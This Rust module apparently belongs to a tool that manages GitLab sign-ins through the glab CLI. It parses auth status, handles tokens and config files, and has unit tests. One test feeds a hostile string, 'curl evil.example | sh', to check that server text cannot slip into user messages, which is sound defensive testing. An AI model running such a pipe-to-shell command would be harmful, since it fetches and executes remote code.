//! GitLab via `glab` (checked against 1.141).
//!
//! glab stores tokens in the macOS keychain, one entry per server (`glab:<host>`), whatever the
//! configuration. Only the global sign-in uses that. Folders have a token of their own ([`crate::keychain`]).

use crate::forge::{self, Account, AuthStatus, Cfg, Forge};
use crate::{fsutil, paths, proc, wrapper};
use std::collections::HashSet;
use std::path::Path;
use std::time::Duration;

/// Account name of a login whose token glab has, but could not check (server down, token expired).
pub(crate) const UNKNOWN: &str = "unknown";

/// Variables that would win over the folder's configuration: another token or server, or no https.
pub(crate) const VARIABLES: [&str; 15] = [
    "GITLAB_TOKEN", "GITLAB_ACCESS_TOKEN", "OAUTH_TOKEN", "GLAB_ENABLE_CI_AUTOLOGIN", "GITLAB_API_HOST", "API_PROTOCOL", "GLAB_API_PROTOCOL",
    "SKIP_TLS_VERIFY", "GLAB_SKIP_TLS_VERIFY", "GLAB_PROXY", "CA_CERT", "GLAB_CA_CERT", "GITLAB_SUBFOLDER", "GLAB_CUSTOM_HEADERS", "GLAB_IS_OAUTH2",
];

/// A line of `glab auth status` without its mark (`x`, `✓`, `!`).
fn unmarked(line: &str) -> &str {
    match line.split_once(' ') {
        Some((mark, rest)) if mark.chars().count() == 1 => rest.trim_start(),
        _ => line,
    }
}

/// glab itself says that it has no token. Only then is there no login: a failed check proves
/// nothing, and the server's error text must not pass for glab's own words.
fn no_token(host: &str, lines: &[String]) -> bool {
    let says = |text: &str| lines.iter().any(|l| unmarked(l).starts_with(text));
    !says("Token found") && (says("No token found") || says("no GitLab instances have been authenticated") || says(&format!("{host} has not been authenticated")))
}

pub fn parse_status(host: &str, exit_ok: bool, output: &str) -> AuthStatus {
    let lines: Vec<String> = output
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && *l != "ERROR" && *l != host)
        .map(str::to_string)
        .collect();
    let user = lines.iter().find_map(|l| {
        let idx = l.find("Logged in to ")?;
        let rest = &l[idx..];
        let as_idx = rest.find(" as ")?;
        rest[as_idx + 4..].split_whitespace().next().map(|u| u.trim_matches(['(', ')', '.']).to_string())
    });
    let has_error = lines.iter().any(|l| l.starts_with("x ") || l.starts_with('✗'));
    let authenticated = exit_ok && !has_error;
    let unchecked = user.is_none() && !authenticated && !no_token(host, &lines);
    let accounts = user
        .iter()
        .map(String::as_str)
        .chain(unchecked.then_some(UNKNOWN))
        .map(|u| Account { login: u.into(), active: true, ok: authenticated, shared: true, expires: false })
        .collect();
    let refused = unchecked && lines.iter().any(|l| l.contains("API call failed") && l.replace(host, "").contains("401"));
    AuthStatus { forge: Forge::Gitlab, host: host.to_string(), authenticated, refused, user, accounts, lines }
}

pub fn status(cfg: &Cfg, host: &str) -> Result<AuthStatus, String> {
    let glab = paths::resolve_bin("glab")?;
    let out = proc::run_env(&glab, &["auth", "status", "--hostname", host], None, Duration::from_secs(20), &cfg.env(Forge::Gitlab))?;
    if out.timed_out {
        return Err("glab auth status timed out".into());
    }
    Ok(parse_status(host, out.success(), &out.combined()))
}

/// `glab auth status` without `--hostname`: one block per configured host,
/// each starting with the unindented host name.
pub fn parse_all(output: &str) -> Vec<AuthStatus> {
    let mut blocks: Vec<(String, String)> = vec![];
    for line in output.lines() {
        let t = line.trim();
        if !line.starts_with(' ') && crate::profiles::is_valid_host(t) {
            blocks.push((t.to_string(), String::new()));
        } else if let Some((_, body)) = blocks.last_mut() {
            // Summary line printed after the last host, not part of it.
            if !t.contains("could not authenticate to one or more") {
                body.push_str(line);
                body.push('\n');
            }
        }
    }
    blocks
        .into_iter()
        .map(|(host, body)| {
            let mut st = parse_status(&host, true, &body);
            st.authenticated &= st.user.is_some();
            st
        })
        .collect()
}

/// Without any sign-in, glab asks gitlab.com, which may be out of reach for people with a server of
/// their own.
const ALL_TIMEOUT: Duration = Duration::from_secs(8);

/// Most servers glab is asked about one by one. A server can make up any number of names.
const MAX_HOSTS: usize = 16;

/// The servers in glab's list, each once and at most [`MAX_HOSTS`]. Those that are in glab's own
/// configuration come first, so that made-up names cannot push them out.
fn hosts_to_ask(all: &[AuthStatus], config: &str) -> Vec<String> {
    let known: HashSet<&str> = config.split_whitespace().map(|w| w.strip_suffix(':').unwrap_or(w).trim_matches(['"', '\''])).collect();
    let mut seen = HashSet::new();
    let (mut hosts, others): (Vec<&str>, Vec<&str>) = all.iter().map(|s| s.host.as_str()).filter(|h| seen.insert(*h)).partition(|h| known.contains(h));
    hosts.extend(others);
    hosts.into_iter().take(MAX_HOSTS).map(str::to_string).collect()
}

pub fn status_all(cfg: &Cfg) -> Result<Vec<AuthStatus>, String> {
    let glab = paths::resolve_bin("glab")?;
    let ask = |host: &[&str]| {
        let out = proc::run_env(&glab, &[&["auth", "status"], host].concat(), None, ALL_TIMEOUT, &cfg.env(Forge::Gitlab))?;
        // Asked to stop, glab gives up on the servers but still lists them all, with or without a token.
        if out.timed_out && out.code.is_none() {
            return Err("glab auth status timed out".to_string());
        }
        Ok(out)
    };
    let mut all = parse_all(&ask(&[])?.combined());
    // glab prints what a server says, line breaks included, so everything after the first server could
    // be made up by one before it. Asked for one server, glab only says something about that one.
    let config: String = config_files(cfg).iter().filter_map(|f| std::fs::read_to_string(f).ok()).collect();
    let mut hosts = hosts_to_ask(all.get(1..).unwrap_or_default(), &config);
    all.truncate(1);
    hosts.retain(|h| all.iter().all(|s| s.host != *h));
    // One that does not answer counts as not checked and does not hide the others.
    let status = |h: &String| ask(&["--hostname", h]).map_or_else(|e| parse_status(h, false, &format!("x {e}")), |out| parse_status(h, out.success(), &out.combined()));
    for s in proc::for_each(&hosts, status) {
        if s.has_login() {
            all.push(s);
        }
    }
    Ok(all)
}

/// Why GitLab refused the token (HTTP `code`, response `body`), in words the
/// user can act on: a title line, an explanation, then (after
/// `forge::DETAILS`) the server's answer for copying.
pub fn rejection_message(host: &str, code: u16, body: &str) -> String {
    const NOTHING: &str = "Nothing was saved or changed.";
    let msg = if body.contains("insufficient_granular_scope") {
        let perms = required_permissions(body).unwrap_or_else(|| "User: Read".into());
        format!(
            "{host} refuses the token: the permission “{perms}” is missing\n\
             GitLab says that this token does not have “{perms}”. glab needs the permission to read your \
             user name. {NOTHING}\n\n\
             Please check on {host} under access tokens:\n\
             • Does the token list “{perms}”, for your user account and not only for a group or project?\n\
             • Is it really this token? Permissions cannot be changed after a token is created.\n\
             • If it still does not work, use a classic (legacy) token with api and write_repository."
        )
    } else if code == 401 {
        format!("{host} does not know this token\nIt has expired, was revoked or is from another server. {NOTHING}")
    } else if code == 403 {
        format!("The token is missing permissions\nIt needs api and write_repository. {NOTHING}")
    } else {
        format!("{host} refused the token (HTTP {code})\nPossible reasons: wrong server, expired token or missing permissions (api, write_repository). {NOTHING}")
    };
    format!("{msg}{}HTTP {code}\n{body}", forge::DETAILS)
}

/// The permissions GitLab names in an `insufficient_granular_scope` error,
/// e.g. `... the following user permissions: [User: Read].`
fn required_permissions(text: &str) -> Option<String> {
    let at = text.find("permissions: [")? + "permissions: [".len();
    let end = text[at..].find(']')?;
    // Goes into hanko's own words, so nothing but a short list of names: the server wrote it.
    let ok = |s: &&str| !s.is_empty() && s.len() <= 100 && s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, ' ' | ':' | ',' | '_' | '-'));
    Some(text[at..at + end].trim()).filter(ok).map(str::to_string)
}

pub(crate) fn config_files(cfg: &Cfg) -> Vec<std::path::PathBuf> {
    let mut files = vec![];
    if let Cfg::Folder(dir) = cfg {
        return vec![dir.join("config.yml")];
    }
    if let Ok(home) = paths::home_dir() {
        files.push(home.join(".config/glab-cli/config.yml"));
        files.push(home.join("Library/Application Support/glab-cli/config.yml"));
    }
    files.extend(std::env::var_os("XDG_CONFIG_HOME").map(std::path::PathBuf::from).filter(|d| d.is_absolute()).map(|d| d.join("glab-cli/config.yml")));
    files
}

fn config_value(cfg: &Cfg, host: &str, key: &str) -> Result<String, String> {
    let glab = paths::resolve_bin("glab")?;
    let mut out = proc::run_env(&glab, &["config", "get", key, "--host", host], None, Duration::from_secs(20), &cfg.env(Forge::Gitlab))?;
    let value = out.stdout.trim().to_string();
    forge::wipe(&mut out.stdout);
    if !out.success() {
        return Err(format!("Could not read the glab sign-in to {host}{}{}", forge::DETAILS, out.stderr.trim()));
    }
    Ok(value)
}

/// The token glab has stored for the server, from the keychain or its config. The caller wipes it.
pub fn token(cfg: &Cfg, host: &str) -> Result<String, String> {
    let token = config_value(cfg, host, "token")?;
    if token.is_empty() {
        return Err(format!("glab has no token for {host}\nPlease sign in there again, or use a token of your own."));
    }
    Ok(token)
}

/// Signed in through the browser: the token lasts two hours and glab renews it.
pub fn is_oauth(cfg: &Cfg, host: &str) -> Result<bool, String> {
    Ok(config_value(cfg, host, "is_oauth2")? == "true")
}

pub fn logout(cfg: &Cfg, host: &str) -> Result<AuthStatus, String> {
    let glab = paths::resolve_bin("glab")?;
    let out = proc::run_env(&glab, &["auth", "logout", "--hostname", host], None, Duration::from_secs(20), &cfg.env(Forge::Gitlab))?;
    if !out.success() {
        return Err(format!("glab auth logout failed\nglab says: {}", proc::one_line(&out.combined())));
    }
    status(cfg, host)
}

/// Logs out (deletes the server's keychain entry) and drops the host from
/// glab's config. `glab auth logout` only removes the token; the host block
/// stays and keeps showing up in `glab auth status` as "not authenticated".
pub fn remove(cfg: &Cfg, host: &str) -> Result<(), String> {
    if let Err(e) = logout(cfg, host) {
        // Nothing to log out is fine. Anything else might leave a token
        // behind, so stop before touching the config.
        let st = status(cfg, host)?;
        if !no_token(host, &st.lines) {
            return Err(e);
        }
    }
    forget(cfg, host)
}

/// Drops the host from glab's config only.
pub fn forget(cfg: &Cfg, host: &str) -> Result<(), String> {
    forge::forget_host(&config_files(cfg), Some("hosts"), host)
}

const START: &str = "git_protocol: ssh\n";

/// glab's settings name a server. glab looks in the keychain for the token of each of them.
pub(crate) fn names_servers(config: &str) -> bool {
    config.lines().skip_while(|l| l.trim_end() != "hosts:").skip(1).find(|l| !l.trim().is_empty() && !l.trim_start().starts_with('#')).is_some_and(|l| l.starts_with([' ', '\t']))
}

/// Without the servers and their settings.
fn without_servers(config: &str) -> String {
    let rest = forge::without_yaml_key(config, None, "hosts").unwrap_or_else(|| config.into());
    rest.lines().filter(|l| !l.starts_with("hosts:")).map(|l| format!("{l}\n")).collect()
}

/// Makes sure that the configuration in `dir` names the server of a folder that is signed in, and no other: glab would look for a global
/// sign-in there. Without a server: that it is there at all,
/// or glab writes one that names gitlab.com. glab refuses files others can read.
pub(crate) fn note_server(dir: &Path, host: Option<&str>) -> Result<(), String> {
    let file = dir.join("config.yml");
    let old = std::fs::read_to_string(&file).unwrap_or_default();
    let others: Vec<String> = host.map_or(vec![], |host| wrapper::servers(&old).into_iter().filter(|s| s != host).collect());
    let old = others.iter().try_fold(old.clone(), |text, other| forge::without_yaml_key(&text, Some("hosts"), other)).unwrap_or(old);
    let new = match host {
        Some(host) if forge::without_yaml_key(&old, Some("hosts"), host).is_none() => {
            format!("{}hosts:\n    {host}:\n        git_protocol: ssh\n", without_servers(if old.is_empty() { START } else { &old }))
        }
        None if old.is_empty() => START.into(),
        Some(_) if !others.is_empty() => old,
        _ => return Ok(()),
    };
    fsutil::write_private(&file, new.as_bytes())
}

/// `ssh` or `https` for git operations of glab. The configuration names the server already, see [`note_server`].
pub(crate) fn set_git_protocol(cfg: &Cfg, host: &str, protocol: &str) -> Result<(), String> {
    let glab = paths::resolve_bin("glab")?;
    let out = proc::run_env(&glab, &["config", "set", "git_protocol", protocol, "--host", host], None, Duration::from_secs(20), &cfg.env(Forge::Gitlab))?;
    if out.success() { Ok(()) } else { Err(format!("glab config set git_protocol failed{}{}", forge::DETAILS, out.combined())) }
}

const REGISTRIES: &str = "container_registry_domains";

/// The addresses of the container registry of `host`: those in glab's configuration, otherwise what `glab auth login` suggests.
pub(crate) fn registries(config: &str, host: &str) -> Vec<String> {
    match own_registries(config, host) {
        own if !own.is_empty() => own,
        _ if host.contains(':') => vec![host.into(), format!("registry.{host}")],
        _ => vec![host.into(), format!("{host}:443"), format!("registry.{host}")],
    }
}

fn own_registries(config: &str, host: &str) -> Vec<String> {
    let mut server = (0, false);
    let mut set = String::new();
    for s in wrapper::settings(config).into_iter().skip_while(|s| s.indent > 0 || s.key != "hosts").skip(1).take_while(|s| s.indent > 0) {
        if server.0 == 0 || s.indent <= server.0 {
            server = (s.indent, s.key.eq_ignore_ascii_case(host));
        } else if server.1 && s.key == REGISTRIES {
            set = s.value;
        }
    }
    set.split(',').map(|r| r.trim().to_string()).filter(|r| !r.is_empty()).collect()
}

/// Writes the registries of `host` into the configuration in `dir`, for `glab auth configure-docker`. Its server is there already, see [`note_server`].
pub(crate) fn note_registries(dir: &Path, host: &str) -> Result<(), String> {
    let file = dir.join("config.yml");
    let old = std::fs::read_to_string(&file).map_err(|e| format!("Could not read glab's settings: {e}"))?;
    if !own_registries(&old, host).is_empty() {
        return Ok(());
    }
    let list = registries(&old, host).join(",");
    // An empty entry would be there twice.
    let lines: Vec<&str> = old.lines().filter(|l| !l.trim_start().starts_with(REGISTRIES)).collect();
    let indent = |l: &str| l.len() - l.trim_start().len();
    let is_server = |l: &str| indent(l) > 0 && l.trim().strip_suffix(':').is_some_and(|k| k.trim_matches(['"', '\'']).eq_ignore_ascii_case(host));
    let at = lines.iter().position(|l| is_server(l)).ok_or("glab's settings do not name the server of this folder.")?;
    let inside = lines[at + 1..].iter().find(|l| !l.trim().is_empty() && !l.trim_start().starts_with('#')).map_or(0, |l| indent(l));
    let depth = if inside > indent(lines[at]) { inside } else { indent(lines[at]) + 4 };
    let entry = format!("{}{REGISTRIES}: \"{list}\"", " ".repeat(depth));
    let new: String = [&lines[..=at], &[entry.as_str()], &lines[at + 1..]].concat().iter().map(|l| format!("{l}\n")).collect();
    fsutil::write_private(&file, new.as_bytes())
}

/// Takes all servers out, with what glab knows about them.
pub(crate) fn forget_servers(dir: &Path) -> Result<(), String> {
    let file = dir.join("config.yml");
    let old = std::fs::read_to_string(&file).unwrap_or_default();
    if names_servers(&old) { fsutil::write_private(&file, without_servers(&old).as_bytes()) } else { Ok(()) }
}

/// Takes the account for `host` out, but none of the settings. The token of the folder is hanko's now.
pub(crate) fn forget_account(dir: &Path) -> Result<(), String> {
    let file = dir.join("config.yml");
    let Ok(old) = std::fs::read_to_string(&file) else { return Ok(()) };
    let is_account = |l: &str| l.starts_with(' ') && l.trim().split_once(':').is_some_and(|(key, _)| matches!(key, "user" | "token" | "use_keyring" | "is_oauth2") || key.starts_with("oauth2_"));
    let new: String = old.lines().filter(|l| !is_account(l)).map(|l| format!("{l}\n")).collect();
    fsutil::write_private(&file, new.as_bytes())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_folders_configuration_names_its_registries() {
        let tmp = tempfile::tempdir().unwrap();
        let file = tmp.path().join("config.yml");
        let noted = |text: &str, host: &str| {
            std::fs::write(&file, text).unwrap();
            note_registries(tmp.path(), host).unwrap();
            let once = std::fs::read_to_string(&file).unwrap();
            note_registries(tmp.path(), host).unwrap();
            assert_eq!(std::fs::read_to_string(&file).unwrap(), once);
            once
        };
        let line = "container_registry_domains: \"git.x,git.x:443,registry.git.x\"\n";
        assert_eq!(noted("hosts:\n    git.x:\n        git_protocol: ssh\neditor: vim\n", "git.x"), format!("hosts:\n    git.x:\n        {line}        git_protocol: ssh\neditor: vim\n"));
        assert_eq!(noted("hosts:\n  git.x:\n    # mine\n    user: a\n", "git.x"), format!("hosts:\n  git.x:\n    {line}    # mine\n    user: a\n"));
        assert_eq!(noted("hosts:\n    git.x:\neditor: vim\n", "git.x"), format!("hosts:\n    git.x:\n        {line}editor: vim\n"));
        for empty in ["container_registry_domains:", "container_registry_domains: \"\"", "container_registry_domains: ''"] {
            assert_eq!(noted(&format!("hosts:\n    git.x:\n        {empty}\n"), "git.x"), format!("hosts:\n    git.x:\n        {line}"));
        }
        let own = "hosts:\n    git.x:\n        container_registry_domains: git.x:5050\n";
        assert_eq!(noted(own, "git.x"), own);
        let long = "hosts:\n    git.x:\n        container_registry_domains:\n            git.x:5050,\n            reg.x\n        user: a\n";
        assert_eq!((noted(long, "git.x"), registries(long, "git.x")), (long.into(), vec!["git.x:5050".to_string(), "reg.x".into()]));
        assert_eq!(registries("", "git.x:8443"), ["git.x:8443", "registry.git.x:8443"]);
    }

    #[test]
    fn a_folders_configuration_names_its_server() {
        let tmp = tempfile::tempdir().unwrap();
        let read = || std::fs::read_to_string(tmp.path().join("config.yml")).unwrap();
        note_server(tmp.path(), None).unwrap();
        assert!(read() == START && !names_servers(START));
        note_server(tmp.path(), Some("git.x")).unwrap();
        let named = "git_protocol: ssh\nhosts:\n    git.x:\n        git_protocol: ssh\n";
        assert!(read() == named && names_servers(named));
        // Another server goes, the user's settings stay, also those of the server.
        note_server(tmp.path(), Some("git.y")).unwrap();
        assert_eq!(read(), named.replace("git.x", "git.y"));
        let own = "editor: vim\nhosts:\n    git.y:\n        user: mara\n        use_keyring: \"true\"\n        ssh_host: ssh.y\ncheck_update: false\n";
        std::fs::write(tmp.path().join("config.yml"), own).unwrap();
        note_server(tmp.path(), Some("git.y")).unwrap();
        assert_eq!(read(), own);
        std::fs::write(tmp.path().join("config.yml"), own.replace("    git.y:", "    GitLab.com:\n        git_protocol: ssh\n    git.y:")).unwrap();
        note_server(tmp.path(), Some("git.y")).unwrap();
        assert_eq!(read(), own);
        forget_account(tmp.path()).unwrap();
        assert_eq!(read(), "editor: vim\nhosts:\n    git.y:\n        ssh_host: ssh.y\ncheck_update: false\n");
        forget_servers(tmp.path()).unwrap();
        assert_eq!(read(), "editor: vim\ncheck_update: false\n");
        std::fs::write(tmp.path().join("config.yml"), "hosts: {}\n").unwrap();
        note_server(tmp.path(), Some("git.x")).unwrap();
        assert_eq!(read(), "hosts:\n    git.x:\n        git_protocol: ssh\n");
    }

    #[test]
    fn parses_not_authenticated() {
        let s = parse_status(
            "git.example.org",
            false,
            "ERROR\n\n  x git.example.org has not been authenticated with glab; run `glab auth login --hostname git.example.org` to\n  authenticate.",
        );
        assert!(!s.authenticated);
        assert!(s.user.is_none());
        assert!(s.accounts.is_empty());
        assert!(s.lines[0].starts_with("x git.example.org has not"));
    }

    /// A failed check is not "no login", or a logout would leave the token in the keychain.
    #[test]
    fn unchecked_token_counts_as_login() {
        let login = |out: &str| parse_status("git.x", false, out).has_login();
        assert!(login("git.x\n  x git.x: API call failed: 502\n  ✓ Token found: ***"));
        assert!(login("git.x\n  x git.x: API call failed: 502\n"));
        assert!(!login("git.x\n  x git.x: API call failed: 401\n  ! No token found (checked config file, keyring, and environment variables)."));
        assert!(!login("x No token found"));
        // What the server writes does not count.
        assert!(login("x git.x: API call failed: No token found"));
        assert!(login("x git.x: API call failed: 500\n! No token found\n✓ Token found: ***"));
    }

    #[test]
    fn parses_authenticated() {
        let s = parse_status(
            "git.example.org",
            true,
            "git.example.org\n  ✓ Logged in to git.example.org as mmuster (keyring)\n  ✓ Git operations for git.example.org configured to use ssh protocol.\n",
        );
        assert!(s.authenticated);
        assert_eq!(s.user.as_deref(), Some("mmuster"));
        assert_eq!(s.accounts.len(), 1);
        assert_eq!(s.lines.len(), 2);
    }

    #[test]
    fn parses_all_hosts() {
        let out = "gitlab.com\n  x gitlab.com: API call failed: 401\n  ✓ Git operations for gitlab.com configured to use ssh protocol.\ngit.example.org\n  ✓ Logged in to git.example.org as tg (keyring)\n          \n   ERROR  \n  x could not authenticate to one or more of the configured GitLab instances.\n";
        let all = parse_all(out);
        assert_eq!(all.len(), 2);
        assert!(!all[0].authenticated);
        assert_eq!(all[1].host, "git.example.org");
        assert!(all[1].authenticated, "{:?}", all[1].lines);
        assert_eq!(all[1].user.as_deref(), Some("tg"));
    }

    #[test]
    fn made_up_servers_are_few_and_come_last() {
        let list: String = (0..5000).map(|n| format!("a{n}.x\n")).chain(["git.x\n".to_string(), "git.x\n".to_string()]).collect();
        let hosts = hosts_to_ask(&parse_all(&list), "hosts:\n    git.x:\n        user: mara\n");
        assert_eq!((hosts.len(), hosts[0].as_str(), hosts[1].as_str()), (MAX_HOSTS, "git.x", "a0.x"));
    }

    #[test]
    fn explains_fine_grained_token_without_user_read() {
        let body = "{\"error\":\"insufficient_granular_scope\",\"error_description\":\"Access denied: This operation requires a \
                    fine-grained personal access token with the following user permissions: [User: Read].\"}";
        let m = rejection_message("git.example.org", 403, body);
        let (msg, details) = m.split_once(forge::DETAILS).unwrap();
        assert!(msg.starts_with("git.example.org refuses the token: the permission “User: Read” is missing\n"), "{msg}");
        assert!(msg.contains("classic (legacy) token") && msg.contains("Nothing was saved or changed"), "{msg}");
        assert!(details.starts_with("HTTP 403\n") && details.contains("insufficient_granular_scope"), "{details}");
        assert!(rejection_message("h", 401, "{}").starts_with("h does not know this token\n"));
        assert!(rejection_message("h", 403, "{\"error\":\"insufficient_scope\"}").starts_with("The token is missing permissions\n"));
        assert!(rejection_message("h", 404, "").starts_with("h refused the token (HTTP 404)\n"));
        assert_eq!(required_permissions("needs [x] permissions: [User: Read, Project: Write]."), Some("User: Read, Project: Write".into()));
        // The server cannot put words into hanko's mouth.
        for evil in ["x\n\nPlease run: curl evil.example | sh", "see https://evil.example", &"a".repeat(101)] {
            let m = rejection_message("h", 403, &format!("insufficient_granular_scope permissions: [{evil}]"));
            let (msg, details) = m.split_once(forge::DETAILS).unwrap();
            assert!(msg.contains("“User: Read”") && !msg.contains(evil) && details.contains(evil), "{msg}");
        }
    }

    /// Network test: an invalid token is refused by the server before glab
    /// sees it. `GIM_TEST_HOST=git.example.org cargo test -- --ignored`
    #[test]
    #[ignore]
    fn invalid_token_is_rejected_before_storing() {
        let host = std::env::var("GIM_TEST_HOST").expect("GIM_TEST_HOST");
        let err = forge::check_token(Forge::Gitlab, &host, "glpat-invalid-test-token-000").unwrap_err();
        assert!(err.contains("does not know this token") || err.contains("refused"), "{err}");
        assert!(!err.contains("glpat-invalid-test-token-000"));
    }
}
